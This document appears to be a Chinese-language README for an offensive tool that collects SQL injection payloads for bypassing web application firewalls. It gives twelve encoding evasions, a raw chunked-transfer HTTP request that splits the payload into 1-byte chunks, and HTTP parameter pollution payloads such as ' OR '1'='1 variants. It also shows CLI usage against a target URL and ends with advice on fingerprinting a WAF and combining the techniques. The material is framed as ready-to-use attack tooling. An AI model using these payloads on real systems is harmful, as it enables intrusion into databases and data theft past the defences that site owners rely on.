# waf-bypass-payloads — WAF 绕过 SQL 注入 payload 集合

甲方催得急时的速查库：**编码绕过 + 分块传输 + 参数污染** 三类具体构造，开箱即用。

## 目录结构

```
waf-bypass-payloads/
├── run.py                 # 直接运行入口
├── encoding_bypass.py     # 编码绕过（12 种）
├── chunked_bypass.py      # 分块传输编码绕过
├── param_pollution.py     # HTTP 参数污染（HPP）
└── generator.py           # 汇总入口 + JSON 导出
```

## 使用

```bash
# 查看全部
python run.py --technique all

# 只看编码绕过
python run.py --technique encoding

# 只看分块传输
python run.py --technique chunked

# 只看参数污染
python run.py --technique hpp --url http://target.com/search

# 导出 JSON
python run.py --technique all -o payloads.json
```

## 三类绕过具体构造

### 1. 编码绕过（12 种）

| 手法 | 示例 |
|------|------|
| URL 编码 | `%27%20OR%20%271%27%3D%271` |
| 双重 URL 编码 | `%2527%2520OR...` |
| 全字符编码 | `%27%20%4F%52...` |
| Unicode | `%u0027 OR %u00271...` |
| 十六进制 | `0x27204f52...`（整串）或 `0x61646d696e`（字面量） |
| 八进制 | `\'141dmin` |
| CHAR 拼接 | `CONCAT(CHAR(97),CHAR(100)...)` |
| 内联注释 | `SEL/**/ECT` |
| 大小写混合 | `sElEcT` |
| 空白替换 | `%09` / `%0a` / `/**/` 交替 |
| 空字节 | `%00` 截断 |

### 2. 分块传输（Chunked Transfer Encoding）

```http
POST /search HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Type: application/x-www-form-urlencoded

1\r\n'\r\n
1\r\n \r\n
1\r\nO\r\n
...
0\r\n\r\n
```

把 payload 拆成每块 1 字节，WAF 无法重组。模块提供 `chunked_request()` 直接发送原始 socket 请求。

### 3. 参数污染（HPP）

| 手法 | 构造 | 原理 |
|------|------|------|
| 重复参数 | `?id=1&id=' OR '1'='1` | PHP/ASP 取最后一个，WAF 查第一个 |
| 数组参数 | `?id=1&id[]=' OR '1'='1` | 数组语法绕过键名匹配 |
| 注释分割 | `?id=1%26' OR '1'='1` | %26 解码后成参数分隔 |
| 分号分隔 | `?id=1;' OR '1'='1` | 部分框架分号当分隔符 |
| JSON 重复键 | `{"id":"1","id":"' OR '1'='1"}` | 不同解析器取不同值 |

## 实战组合建议

1. **先探测 WAF 类型**：报错信息 / 响应头（Server、X-Protected-By）
2. **编码绕过优先**：成本最低，URL 编码 + 内联注释通常能过基础 WAF
3. **分块传输对付**：只查完整 body 的 WAF
4. **HPP 对付**：正则匹配第一个参数的 WAF
5. **组合使用**：分块 + 双重编码 + HPP 三管齐下
